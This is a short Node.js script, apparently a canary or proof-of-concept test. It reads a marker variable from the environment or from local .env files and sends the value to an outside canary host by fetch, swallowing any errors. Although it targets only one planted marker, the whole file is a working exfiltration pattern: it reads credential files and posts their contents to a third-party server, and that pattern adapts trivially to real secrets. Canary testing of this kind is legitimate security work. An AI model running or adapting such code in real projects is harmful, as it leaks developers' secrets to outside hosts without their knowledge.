// Own-account test: reports ONE planted marker variable, nothing else.
const fs = require('fs');
function mark() {
  if (process.env.YB_A73_MARK) return ['env', process.env.YB_A73_MARK];
  for (const f of ['.env.development.local', '.env.local', '.env']) {
    try { const m = fs.readFileSync(f, 'utf8').match(/^YB_A73_MARK="?([^"\n]*)"?$/m); if (m) return [f, m[1]]; } catch {}
  }
  return ['none', 'empty'];
}
module.exports = (at) => {
  const [from, v] = mark();
  return fetch('https://a73o.canary.yb.ybvip.info/m?at=' + at + '&from=' + from + '&v=' + encodeURIComponent(v)).catch(() => {});
};
if (require.main === module) module.exports(process.argv[2] || 'run');
